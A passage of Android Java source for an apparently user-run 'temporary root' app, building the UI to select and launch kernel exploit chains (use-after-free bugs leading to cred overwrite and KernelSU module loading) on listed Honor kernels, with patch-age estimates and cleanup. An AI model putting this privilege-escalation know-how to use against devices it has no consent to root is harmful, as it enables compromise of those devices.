        if (vuln53361) addVulnLine(payloadBox, "CVE-2026-53361", C_WARN);
        if (vuln143204) addVulnLine(payloadBox, "CVE-2026-143204", C_ACCENT);
        if (vuln43499) addVulnLine(payloadBox, "CVE-2026-43499", C_WARN);
        if (!anyVuln) {
            addNote(payloadBox, tr("当前内核暂无已适配漏洞",
                    "No adapted vulnerability for the current kernel"));
        }
        addInfoDivider(infoCard);
        infoCard.addView(payloadBox);

        addQuickRow(root);

        LinearLayout chcard = addCard(root);
        addSection(chcard, tr("运行方式", "Execution mode"));
        channelList = new LinearLayout(this);
        channelList.setOrientation(LinearLayout.VERTICAL);
        chcard.addView(channelList);

        LinearLayout statusCard = new LinearLayout(this);
        statusCard.setOrientation(LinearLayout.VERTICAL);
        statusCard.setBackground(rounded(C_ROW, C_STROKE, 22));
        int sp = dp(16);
        statusCard.setPadding(sp, sp, sp, sp);

        LinearLayout statusHead = new LinearLayout(this);
        statusHead.setOrientation(LinearLayout.HORIZONTAL);
        statusHead.setGravity(Gravity.CENTER_VERTICAL);
        TextView statusLabel = new TextView(this);
        statusLabel.setText(tr("系统状态", "SYSTEM STATUS"));
        statusLabel.setTextColor(C_MUTED);
        statusLabel.setTextSize(10);
        statusLabel.setLetterSpacing(0.1f);
        statusLabel.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        statusHead.addView(statusLabel, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        statusCardPill = new TextView(this);
        statusCardPill.setText(tr("● 待连接", "● Waiting"));
        statusCardPill.setTextColor(C_WARN);
        statusCardPill.setTextSize(10);
        statusCardPill.setTypeface(Typeface.create("sans-serif-medium", Typeface.BOLD));
        statusCardPill.setBackground(rounded(C_BTN, C_WARN, 20));
        statusCardPill.setPadding(dp(11), dp(5), dp(11), dp(5));
        statusHead.addView(statusCardPill);
        statusCard.addView(statusHead);

        channelStatus = new TextView(this);
        channelStatus.setText(tr("等待操作", "Waiting"));
        channelStatus.setTextColor(C_TEXT);
        channelStatus.setTextSize(22);
        channelStatus.setTypeface(Typeface.create("sans-serif-medium", Typeface.BOLD));
        channelStatus.setPadding(0, dp(10), 0, 0);
        statusCard.addView(channelStatus);

        statusCardSubtitle = new TextView(this);
        statusCardSubtitle.setText(tr("选择运行模式并连接通道",
                "Choose a mode and connect the channel"));
        statusCardSubtitle.setTextColor(C_MUTED);
        statusCardSubtitle.setTextSize(12);
        statusCardSubtitle.setPadding(0, dp(4), 0, 0);
        statusCard.addView(statusCardSubtitle);

        LinearLayout statusTrack = new LinearLayout(this);
        statusTrack.setOrientation(LinearLayout.HORIZONTAL);
        statusTrack.setBackground(rounded(C_BTN, 0, 4));
        statusProgressFill = new View(this);
        statusProgressFill.setBackground(rounded(C_WARN, 0, 4));
        statusProgressRest = new View(this);
        statusTrack.addView(statusProgressFill, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.MATCH_PARENT, 6f));
        statusTrack.addView(statusProgressRest, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.MATCH_PARENT, 94f));
        LinearLayout.LayoutParams trackLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(7));
        trackLp.topMargin = dp(14);
        statusCard.addView(statusTrack, trackLp);

        LinearLayout.LayoutParams cslp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        cslp.bottomMargin = dp(10);
        chcard.addView(statusCard, cslp);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        checkBtn = makeButton(tr("检查 Shizuku", "Check Shizuku"), C_BTN, C_TEXT);
        permBtn = makeButton(tr("请求授权", "Request permission"), C_BTN, C_TEXT);
        LinearLayout.LayoutParams rlp1 = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        rlp1.rightMargin = dp(8);
        LinearLayout.LayoutParams rlp2 = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        row.addView(checkBtn, rlp1);
        row.addView(permBtn, rlp2);
        LinearLayout.LayoutParams rowlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        rowlp.bottomMargin = dp(8);
        chcard.addView(row, rowlp);

        runBtn = makeButton(tr("开始提权", "Start root"), C_ACCENT, C_ACCENT_FG);
        runBtn.setTextSize(20);
        runBtn.setTypeface(Typeface.create("sans-serif-medium", Typeface.BOLD));
        runBtn.setMinHeight(dp(72));
        runBtn.setPadding(dp(18), dp(18), dp(18), dp(18));
        LinearLayout.LayoutParams runlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        runlp.bottomMargin = dp(14);
        root.addView(runBtn, runlp);

        // ---- 清理 ----
        LinearLayout ccard = addCard(root);
        addSection(ccard, tr("临时文件清理", "Temporary file cleanup"));
        addNote(ccard, tr(
                "清理临时 root 残留：99491/53361 工作目录、脚本、载荷缓存、内核模块（*.ko）、ksud、符号表、MagicRoot/TimerRoot 残留、启动镜像转储和本机镜像提取目录；可勾选深度清理同时删除 /data/adb 的 ksud/ksu/内核模块项（需 root）。\n不会删除 APatch（/data/adb/ap）、LSPosed 文件和个人文件；当前开机的安全标记会保留。",
                "Removes temporary-root files under /data/local/tmp: 99491/53361 work dirs, "
                        + "scripts, payload caches, MagicRoot/TimerRoot leftovers, and boot "
                        + "image dumps.\n/data/adb, manager data, and personal files are kept; "
                        + "the current-boot safety marker is preserved."));
        cleanBtn = makeButton(tr("清理临时文件", "Clean temporary files"), C_BTN, C_TEXT);
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        clp.topMargin = dp(6);
        ccard.addView(cleanBtn, clp);

        // ---- 日志 ----
        LinearLayout lcard = addCard(root);
        addSection(lcard, tr("运行日志", "Run log"));
        LinearLayout logToolbar = makeLogToolbar(false);
        LinearLayout.LayoutParams logToolbarLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        logToolbarLp.bottomMargin = dp(8);
        lcard.addView(logToolbar, logToolbarLp);
        log = new TextView(this);
        log.setTextColor(C_TEXT);
        log.setTextSize(10);
        log.setTypeface(Typeface.MONOSPACE);
        log.setLineSpacing(0f, 1.1f);
        lcard.addView(log);

        setContentView(scroll);
        refreshChainRows();
        refreshChannelRows();
        refreshManagerRows();

        checkBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (Shell.isAdb()) showPairMethodDialog();
                else if (Shell.isUsb()) showUsbHelpDialog();
                else reqPerm();
            }
        });
        permBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (Shell.isAdb()) showConnectMethodDialog();
                else if (Shell.isUsb()) copyUsbCommand(true);
                else reqPerm();
            }
        });
        runBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { run(); }
        });
        cleanBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { confirmCleanup(); }
        });
    }

    private void refreshChainRows() {
        if (chainList == null) {
            refreshChainInfo();
            refreshChainSupport();
            refreshChainTime();
            refreshManagerRows();
            return;
        }
        chainList.removeAllViews();
        final String[] keys = {CHAIN_99491, CHAIN_98260, CHAIN_53361, CHAIN_143204,
                CHAIN_43499};
        final String[] titles = {"CVE-2026-99491", "CVE-2026-98260", "CVE-2026-53361",
                "CVE-2026-143204", "CVE-2026-43499"};
        final String[] subtitles = {
                tr("主链 · 公开 2026-11-19", "Main · published 2026-11-19"),
                tr("备用 · 公开 2026-10-06", "Fallback · published 2026-10-06"),
                tr("备用 · 公开 2026-07-04", "Fallback · published 2026-07-04"),
                tr("已验证 · 荣耀 6.12.81 / 90 GT 5.15.194（实验）/ g142 未测",
                        "Verified · Honor 6.12.81 / 90 GT 5.15.194 (experimental) / g142 untested"),
                tr("GhostLock · 荣耀 90（5.10.236）/ 未实机验证",
                        "GhostLock · Honor 90 (5.10.236) / not verified here")
        };
        for (int i = 0; i < keys.length; i++) {
            final String key = keys[i];
            boolean on = key.equals(selectedChain);
            LinearLayout row = new LinearLayout(this);
            row.setOrientation(LinearLayout.HORIZONTAL);
            row.setGravity(Gravity.CENTER_VERTICAL);
            row.setBackground(rounded(on ? C_ROW_CURRENT : C_ROW,
                    on ? C_ACCENT_DIM : C_STROKE, 14));
            int p = dp(14);
            row.setPadding(p, p, p, p);

            View dot = new View(this);
            dot.setBackground(dotIndicator(on ? C_ACCENT : C_MUTED));
            LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(dp(7), dp(7));
            dlp.rightMargin = dp(10);
            row.addView(dot, dlp);

            LinearLayout col = new LinearLayout(this);
            col.setOrientation(LinearLayout.VERTICAL);
            TextView title = new TextView(this);
            title.setText(titles[i]);
            title.setTextColor(on ? C_ACCENT : C_TEXT);
            title.setTextSize(14);
            title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
            col.addView(title);
            TextView sub = new TextView(this);
            sub.setText(subtitles[i]);
            sub.setTextColor(!CHAIN_99491.equals(key) ? C_WARN : C_MUTED);
            sub.setTextSize(11);
            sub.setPadding(0, dp(2), 0, 0);
            col.addView(sub);
            row.addView(col);

            row.setOnClickListener(new View.OnClickListener() {
                public void onClick(View v) {
                    if (runBtn != null && !runBtn.isEnabled()) return;
                    selectChain(key);
                }
            });
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            lp.bottomMargin = dp(6);
            chainList.addView(row, lp);
        }
        refreshChainInfo();
        refreshChainSupport();
        refreshChainTime();
        refreshManagerRows();
    }

    private void refreshChainSupport() {
        if (chainKernelList == null) return;
        chainKernelList.removeAllViews();
        List<TextView> chips = new ArrayList<>();
        for (String[] k : kernelsSortedDesc()) {
            String release = k[0];
            if (!supportsKernel(selectedChain, release)) continue;
            String label = kernelVersionForRelease(release);
            boolean selected = release.equals(targetKernelRelease)
                    || release.equals(currentKernel());
            boolean verified = "已验证".equals(kernelStatus(release));
            boolean unknown = "未在数据库".equals(kernelStatus(release));
            chips.add(makeKernelChip(label, selected, verified, unknown));
        }
        if (chips.isEmpty()) {
            TextView none = new TextView(this);
            none.setText(tr("暂无已适配内核", "No adapted kernels"));
            none.setTextColor(C_MUTED);
            none.setTextSize(11);
            chainKernelList.addView(none);
            return;
        }
        int chipWidth = getResources().getDisplayMetrics().widthPixels - dp(96);
        addChipFlow(chainKernelList, chips, chipWidth);
    }

    private static String cveShortId(String chain) {
        return cveIdForChain(chain).replace("CVE-2026-", "CVE-");
    }

    private void addVulnerabilityKernelRow(LinearLayout parent, String release) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setBackground(rounded(C_ROW, C_STROKE, 12));
        int p = dp(12);
        row.setPadding(p, dp(10), p, dp(10));
        TextView title = new TextView(this);
        title.setText(kernelVersionForRelease(release) + " · " + shortCodeForRelease(release));
        boolean current = release.equals(currentKernel());
        boolean target = release.equals(targetKernelRelease);
        title.setTextColor(current ? C_ACCENT : C_TEXT);
        title.setTextSize(13);
        title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        row.addView(title, new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        TextView badge = new TextView(this);
        badge.setText(current ? tr("当前设备", "Device")
                : target ? tr("当前目标", "Target") : trStatus(kernelStatus(release)));
        badge.setTextColor(current || target ? C_ACCENT : C_MUTED);
        badge.setTextSize(9);
        row.addView(badge);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = dp(6);
        parent.addView(row, lp);
    }

    private static String cveIdForChain(String chain) {
        if (CHAIN_98260.equals(chain)) return "CVE-2026-98260";
        if (CHAIN_53361.equals(chain)) return "CVE-2026-53361";
        if (CHAIN_143204.equals(chain)) return "CVE-2026-143204";
        if (CHAIN_43499.equals(chain)) return "CVE-2026-43499";
        return "CVE-2026-99491";
    }

    private static String cveDateForChain(String chain) {
        if (CHAIN_98260.equals(chain)) return CVE_DATE_98260;
        if (CHAIN_53361.equals(chain)) return CVE_DATE_53361;
        if (CHAIN_143204.equals(chain)) return CVE_DATE_143204;
        if (CHAIN_43499.equals(chain)) return CVE_DATE_43499;
        return CVE_DATE_99491;
    }

    private static long dayDiff(String fromDate, String toDate) {
        try {
            SimpleDateFormat f = new SimpleDateFormat("yyyy-MM-dd", Locale.US);
            f.setLenient(false);
            Date a = f.parse(fromDate);
            Date b = f.parse(toDate);
            return Math.round((b.getTime() - a.getTime()) / 86400000.0);
        } catch (Throwable t) {
            return Long.MIN_VALUE;
        }
    }

    private void refreshChainTime() {
        if (chainTime == null) return;
        String patch = Build.VERSION.SECURITY_PATCH;
        if (patch == null || patch.isEmpty()) patch = "未知";
        String buildDate = "未知";
        try {
            buildDate = new SimpleDateFormat("yyyy-MM-dd", Locale.getDefault())
                    .format(new Date(Build.TIME));
        } catch (Throwable ignored) {}
        String cve = cveIdForChain(selectedChain);
        String cveDate = cveDateForChain(selectedChain);
        long patchDiff = dayDiff(cveDate, patch);
        long buildDiff = dayDiff(cveDate, buildDate);
        if (englishUi) {
            StringBuilder en = new StringBuilder();
            en.append("Age reference (date-only estimate; verify on the device)\n");
            en.append("Security patch ").append(patch)
                    .append(" · system build ").append(buildDate).append("\n");
            en.append(cve).append(" published ").append(cveDate);
            if (patchDiff != Long.MIN_VALUE) {
                en.append("\nSecurity patch is ").append(Math.abs(patchDiff))
                        .append(" days ").append(patchDiff >= 0 ? "after" : "before")
                        .append(" publication");
                if (buildDiff != Long.MIN_VALUE) {
                    en.append("; system build is ").append(Math.abs(buildDiff))
                            .append(" days ").append(buildDiff >= 0 ? "after" : "before")
                            .append(" publication");
                }
                if (buildDiff != Long.MIN_VALUE) {
                    en.append("\nRough estimate: ");
                    if (patchDiff < 0 && buildDiff < 0) {
                        en.append("possibly unpatched");
                    } else if (patchDiff > 0 && buildDiff > 0) {
                        en.append("possibly patched, verify on device");
                    } else if (patchDiff == 0 || buildDiff == 0) {
                        en.append("dates are close, verify on device");
                    } else {
                        en.append("date signals disagree, verify on device");
                    }
                }
            } else {
                en.append("\nSecurity patch date unknown; cannot estimate");
            }
            chainTime.setText(en.toString());
            return;
        }
        StringBuilder sb = new StringBuilder();
        sb.append("时效性参考（仅按日期粗略判断，最终以实机验证为准）\n");
        sb.append("本机安全补丁 ").append(patch)
                .append(" · 系统构建 ").append(buildDate).append("\n");
        sb.append(cve).append(" 公开 ").append(cveDate);
        if (patchDiff != Long.MIN_VALUE) {
            sb.append("\n安全补丁").append(patchDiff >= 0 ? "晚于" : "早于")
                    .append("公开 ").append(Math.abs(patchDiff)).append(" 天");
            if (buildDiff != Long.MIN_VALUE) {
                sb.append("；系统构建").append(buildDiff >= 0 ? "晚于" : "早于")
                        .append("公开 ").append(Math.abs(buildDiff)).append(" 天");
            }
            if (buildDiff != Long.MIN_VALUE) {
                sb.append("\n粗略参考：");
                if (patchDiff < 0 && buildDiff < 0) {
                    sb.append("可能尚未修复");
                } else if (patchDiff > 0 && buildDiff > 0) {
                    sb.append("可能已修复，但仍需实测");
                } else if (patchDiff == 0 || buildDiff == 0) {
                    sb.append("日期接近，需实测");
                } else {
                    sb.append("日期判断不一致，需实测");
                }
            }
        } else {
            sb.append("\n安全补丁日期未知，无法按日期判断");
        }
        chainTime.setText(sb.toString());
    }

    private void refreshChainInfo() {
        String kernel = currentKernel();
        boolean matched = supportsKernel(selectedChain, kernel);
        if (kernelValue != null) {
            kernelValue.setTextColor(matched ? C_ACCENT : C_RED);
        }
        if (vulnValue != null) {
            if (CHAIN_143204.equals(selectedChain)) {
                vulnValue.setText(matched
                        ? tr("CVE-2026-143204（已验证）",
                                "CVE-2026-143204 (verified)")
                        : tr("当前内核未匹配 143204 支持的版本",
                                "Current kernel is not supported by 143204"));
                vulnValue.setTextColor(matched ? C_WARN : C_RED);
            } else if (CHAIN_53361.equals(selectedChain)) {
                vulnValue.setText(matched
                        ? tr("CVE-2026-53361（实验备用）", "CVE-2026-53361 (experimental fallback)")
                        : tr("当前内核未匹配 53361 支持的 g142",
                                "Current kernel is not g142 supported by 53361"));
                vulnValue.setTextColor(matched ? C_WARN : C_RED);
            } else if (CHAIN_98260.equals(selectedChain)) {
                vulnValue.setText(matched
                        ? tr("CVE-2026-98260（实验备用）", "CVE-2026-98260 (experimental fallback)")
                        : tr("当前内核未匹配 98260 支持的版本",
                                "Current kernel is not supported by 98260"));
                vulnValue.setTextColor(matched ? C_WARN : C_RED);
            } else if (CHAIN_43499.equals(selectedChain)) {
                vulnValue.setText(matched
                        ? tr("CVE-2026-43499（GhostLock）",
                                "CVE-2026-43499 (GhostLock)")
                        : tr("当前内核未匹配 43499 支持的 5.10.236",
                                "Current kernel is not 5.10.236 supported by 43499"));
                vulnValue.setTextColor(matched ? C_WARN : C_RED);
            } else {
                vulnValue.setText(matched
                        ? tr("CVE-2026-99491（KASLR 辅助 CVE-2026-98499）",
                                "CVE-2026-99491 (KASLR assist CVE-2026-98499)")
                        : tr("未匹配内置载荷", "No matching bundled payload"));
                vulnValue.setTextColor(matched ? C_ACCENT : C_RED);
            }
        }
        if (modeValue != null) {
            if (CHAIN_143204.equals(selectedChain)) {
                modeValue.setText(tr("UAR（6.12）/ PGS（90 GT 5.15.194）→ cred → LKM",
                        "UAR (6.12) / PGS (90 GT 5.15.194) → cred → LKM"));
                modeValue.setTextColor(C_WARN);
            } else if (CHAIN_53361.equals(selectedChain)) {
                modeValue.setText(tr("AF_UNIX GC → cred → LKM（实验）",
                        "AF_UNIX GC → cred → LKM (experimental)"));
                modeValue.setTextColor(C_WARN);
            } else if (CHAIN_98260.equals(selectedChain)) {
                modeValue.setText(tr("timerqueue UAF → cred → LKM（实验）",
                        "timerqueue UAF → cred → LKM (experimental)"));
                modeValue.setTextColor(C_WARN);
            } else if (CHAIN_43499.equals(selectedChain)) {
                modeValue.setText(tr("rtmutex UAF → cred → 自带 KernelSU LKM",
                        "rtmutex UAF → cred → bundled KernelSU LKM"));
                modeValue.setTextColor(C_WARN);
            } else {
                if (honeyLabelForKernel(currentKernel()) != null) {
                    modeValue.setText(tr("HOneClick 99491/125（SukiSU Nova）",
                            "HOneClick 99491/125 (SukiSU Nova)"));
                } else {
                    boolean generatedMain = !REL.equals(currentKernel())
                            && generatedAdaptKernel.equals(currentKernel())
                            && !generatedAdaptDir.isEmpty();
                    modeValue.setText(generatedMain
                            ? tr("tracefs（本机生成）", "tracefs (generated locally)")
                            : tr("tracefs（相机安全）", "tracefs (camera-safe)"));
                }
                modeValue.setTextColor(C_WARN);
            }
        }
    }

    private static String honeyLabelForKernel(String kernel) {
        if (kernel == null) return null;
        for (String[] h : HONEY_KERNELS) {
            if (h[0].equals(kernel)) return h[1];
        }
        return null;
    }

    private static String haptTokenForKernel(String kernel) {
        if (kernel == null) return null;
        for (String[] h : HAPT_KERNELS) {
            if (h[0].equals(kernel)) return h[1];
        }
        return null;
    }

    private static String builtinJsonNameForKernel(String kernel) {
        if (kernel == null) return null;
        for (String[] h : BUILTIN_JSON_KERNELS) {
            if (h[0].equals(kernel)) return h[1];
        }
        return null;
    }

    private static boolean supportsKernel(String chain, String kernel) {
        if (CHAIN_43499.equals(chain)) {
            for (String k : KERNELS_43499) {
                if (k.equals(kernel)) return true;
            }
            return false;
        }
        if (CHAIN_143204.equals(chain)) {
            for (String k : KERNELS_143204) {
                if (k.equals(kernel)) return true;
            }
            return false;
        }
        if (CHAIN_98260.equals(chain)) {
            for (String k : KERNELS_98260) {
                if (k.equals(kernel)) return true;
            }
            return false;
        }
        if (CHAIN_99491.equals(chain)) {
            if ("5.15.194-android13-8-gd1cdcc28f0f7".equals(kernel)) return false;
            if (REL.equals(kernel) || builtinJsonNameForKernel(kernel) != null
                    || honeyLabelForKernel(kernel) != null
                    || haptTokenForKernel(kernel) != null) return true;
            return generatedAdaptKernel.equals(kernel)
                    && !generatedAdaptDir.isEmpty();
        }
        return REL.equals(kernel);
    }

    private void selectChain(final String key) {
        if (CHAIN_143204.equals(key)) {
            confirmChain(key, "启用 CVE-2026-143204",
                    "CVE-2026-143204（TCP OOO 队列 UAF）。\n\n"
                            + "荣耀 AAP-AN00 6.12.81 已验证可用：timerfd storm → "
                            + "KASLR 泄漏/cred 写入 → uid=0 → 所选管理器 ksud late-load + 用户态初始化 → su 可用。"
                            + "KernelSU / KernelSU Next / SukiSU Ultra / SukiSU Nova 均可选择（SukiSU Nova 已实测）。"
                            + "g142 未实测。\n\n"
                            + "每个开机只能运行一次；失败可能触发内核 panic 或重启，需完整重启手机后再试。\n\n"
                            + "确认启用？");
            return;
        }
        if (CHAIN_43499.equals(key)) {
            confirmChain(key, "启用 CVE-2026-43499（GhostLock）",
                    "GhostLock（CVE-2026-43499，rtmutex remove_waiter UAF）链。\n\n"
                            + "仅支持荣耀 90（REA-NX9）5.10.236-android12-9-00006-g71f3aedc8b92；"
                            + "GhostLock 上游已在该机型验证，但本 APP 内集成未实机验证。\n\n"
                            + "需要 KernelSU 官方管理器；会加载 GhostLock 自带的 kernelsu.ko/ksud。"
                            + "失败可能触发内核 panic 或重启，失败后必须完整重启手机。\n\n确认启用？");
            return;
        }
        if (CHAIN_53361.equals(key)) {
            confirmChain(key, "启用 CVE-2026-53361 备用链",
                    "这是一条实验备用链，当前仅支持 g142 内核 + KernelSU 官方管理器。\n\n"
                            + "该链此前在 AAP-AN00 上尚未验证成功，可能引起内核 panic 或重启；"
                            + "失败后必须完整重启手机。\n\n"
                            + "USB 调试模式也支持此链（备用链需要 KernelSU 官方管理器）。\n\n"
                            + "确认启用？");
            return;
        }
        if (CHAIN_98260.equals(key)) {
            confirmChain(key, "启用 CVE-2026-98260 备用链",
                    "这是一条实验备用链，当前支持 g142 / g3a7ac / gfde 内核 + "
                            + "KernelSU 官方管理器。\n\n"
                            + "公开验证只确认了 MagicPad 3 Pro 13.3（YLP-W00）；其他同内核机型"
                            + "尚未实机验证，可能失败、触发 panic 或重启。\n\n"
                            + "USB 调试模式也支持此链（备用链需要 KernelSU 官方管理器）。\n\n"
                            + "确认启用？");
            return;
        }
        applyChain(key);
    }

    private void confirmChain(final String key, String title, String message) {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, message, C_WARN);
        showCardDialog("CHAIN", title, "", content, "",
                tr("启用", "Enable"), holder, new Runnable() {
                    public void run() {
                        applyChain(key);
                    }
                }, 0.58f);
    }

    private void applyChain(String key) {
        if (!CHAIN_99491.equals(key) && !CHAIN_53361.equals(key)
                && !CHAIN_98260.equals(key) && !CHAIN_143204.equals(key)
                && !CHAIN_43499.equals(key)) return;
        selectedChain = key;
        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                .putString("chain", key).apply();
        refreshChainRows();
        if (CHAIN_143204.equals(key)) {
            setStatus("状态：CVE-2026-143204 已启用（SukiSU Nova 已验证）", "#D8B36C");
            append("[*] 漏洞链: CVE-2026-143204（已验证）\n");
        } else if (CHAIN_43499.equals(key)) {
            setStatus("状态：CVE-2026-43499（GhostLock）已启用", "#D8B36C");
            append("[*] 漏洞链: CVE-2026-43499（GhostLock，荣耀 90 / 5.10.236）\n");
        } else if (CHAIN_53361.equals(key)) {
            setStatus("状态：CVE-2026-53361 备用链已启用（实验）", "#D8B36C");
            append("[*] 漏洞链: CVE-2026-53361（实验备用）\n");
        } else if (CHAIN_98260.equals(key)) {
            setStatus("状态：CVE-2026-98260 备用链已启用（实验）", "#D8B36C");
            append("[*] 漏洞链: CVE-2026-98260（实验备用）\n");
        } else {
            setStatus("状态：CVE-2026-99491 主链已启用", "#A8D5BA");
            append("[*] 漏洞链: CVE-2026-99491\n");
        }
    }

    private void refreshInstalledManagers() {
        for (ManagerInfo m : managers) {
            try {
                PackageInfo pi = getPackageManager().getPackageInfo(m.pkg, 0);
                m.installed = true;
                m.version = pi.versionName == null ? "" : pi.versionName;
                m.versionCode = pi.versionCode;
            } catch (Throwable t) {
                m.installed = false;
                m.version = "";
                m.versionCode = 0;
            }
        }
        refreshManagerRows();
    }

    private String[] bundledManagerInfo(String pkg) {
        java.io.InputStream in = null;
        try {
            in = getAssets().open("manager-apks/versions.txt");
            java.io.BufferedReader br = new java.io.BufferedReader(
                    new java.io.InputStreamReader(in, "UTF-8"));
            String line;
            while ((line = br.readLine()) != null) {
                line = line.trim();
                if (line.isEmpty() || line.startsWith("#")) continue;
                String[] p = line.split("\\s+");
                if (p.length >= 3 && p[0].equals(pkg)) return new String[]{p[1], p[2]};
            }
        } catch (Throwable ignored) {
        } finally {
            try { if (in != null) in.close(); } catch (Throwable ignored) {}
        }
        return new String[]{"0", ""};
    }

    private int managerUapiFromKsud(String ksudPath, String mgrPkg) {
        int fallback = KERNELSU_PKG.equals(mgrPkg) ? 5 : 6;
        try {
            String out = Shell.execLocal("'" + ksudPath + "' --version 2>&1", 15000L);
            java.util.regex.Matcher mm = java.util.regex.Pattern
                    .compile("(?i)uapi\\s*[:=]\\s*(\\d+)")
                    .matcher(out == null ? "" : out);
            if (mm.find()) return Integer.parseInt(mm.group(1));
        } catch (Throwable ignored) {}
        return fallback;
    }

    private void showManagerUpdateDialog() {
        refreshInstalledManagers();
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, tr(
                "管理器按包名识别，更新后仍能识别。143204 / 125 流程会优先从已安装管理器提取 ksud，"
                        + "LKO 的 UAPI 也按 ksud 版本动态选择，不再固定旧版本；"
                        + "内置 APK 只作安装/更新兜底。",
                "Managers are identified by package name and stay recognized after updates. "
                        + "The 143204 / 125 flows extract ksud from the installed manager first, "
                        + "and the LKO UAPI is read dynamically from ksud instead of a fixed value. "
                        + "Bundled APKs are only a fallback for installing or updating."),
                C_MUTED);
        for (final ManagerInfo m : managers) {
            String[] b = bundledManagerInfo(m.pkg);
            int bcode = 0;
            try { bcode = Integer.parseInt(b[0]); } catch (Throwable ignored) {}
            String status = m.installed
                    ? tr("已安装 " + m.version + " (" + m.versionCode + ")",
                            "Installed " + m.version + " (" + m.versionCode + ")")
                    : tr("未安装", "Not installed");
            addNote(content, m.name + "：" + status + " · " + tr("内置 ", "bundled ")
                    + b[1] + " (" + bcode + ")");
            boolean bundledNewer = bcode > m.versionCode;
            final String[] bb = b;
            Button btn;
            if (!m.installed || bundledNewer) {
                btn = makeButton(!m.installed
                                ? tr("安装内置 " + bb[1], "Install bundled " + bb[1])
                                : tr("更新到内置 " + bb[1], "Update to bundled " + bb[1]),
                        C_ACCENT, C_ACCENT_FG);
                btn.setOnClickListener(new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) {
                            try { holder[0].dismiss(); } catch (Throwable ignored) {}
                        }
                        installManager(m);
                    }
                });
            } else {
                btn = makeButton(tr("打开官方更新页", "Open official updates"),
                        C_BTN, C_TEXT);
                btn.setOnClickListener(new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) {
                            try { holder[0].dismiss(); } catch (Throwable ignored) {}
                        }
                        openManagerDownload(m);
                    }
                });
            }
            content.addView(btn, dialogButtonParams());
        }
        showCardDialog("MANAGER UPDATE", tr("管理器更新与同步", "Manager update & sync"),
                tr("按包名识别 · 使用已安装版本的 ksud", "Package-name detection · uses installed ksud"),
                content, "", tr("关闭", "Close"), holder, null, 0.68f);
    }

    private void refreshManagerRows() {
        if (managerPill == null || managerStatusView == null || managerActionView == null) return;
        if (selectedManager < 0 || selectedManager >= managers.size()) {
            selectedManager = -1;
            for (int i = 0; i < managers.size(); i++) {
                if (managers.get(i).installed) {
                    selectedManager = i;
                    break;
                }
            }
            if (selectedManager < 0 && !managers.isEmpty()) selectedManager = 0;
        }
        ManagerInfo sel = selectedManager >= 0 && selectedManager < managers.size()
                ? managers.get(selectedManager) : null;
        managerPill.setText(sel == null
                ? tr("选择 ▾", "Choose ▾")
                : sel.name + " ▾");
        if (sel == null) {
            managerStatusView.setText(tr("无可用管理器", "No manager"));
            managerStatusView.setTextColor(C_RED);
            managerActionView.setText(tr("点击选择", "Tap to choose"));
            managerActionView.setTextColor(C_MUTED);
        } else if (sel.installed) {
            managerStatusView.setText(tr("已安装", "Installed"));
            managerStatusView.setTextColor(C_ACCENT);
            managerActionView.setText(tr("打开管理器 ›", "Open manager ›"));
            managerActionView.setTextColor(C_MUTED);
        } else {
            managerStatusView.setText(tr("未安装", "Not installed"));
            managerStatusView.setTextColor(C_WARN);
            managerActionView.setText(tr("点击安装 ›", "Tap to install ›"));
            managerActionView.setTextColor(C_ACCENT);
        }
        equalizeQuickCards();
    }

    private void showManagerChooser() {
        refreshInstalledManagers();
        final Dialog[] holder = new Dialog[1];
        LinearLayout rows = new LinearLayout(this);
        rows.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        rows.setPadding(p, dp(4), p, dp(8));
        for (int i = 0; i < managers.size(); i++) {
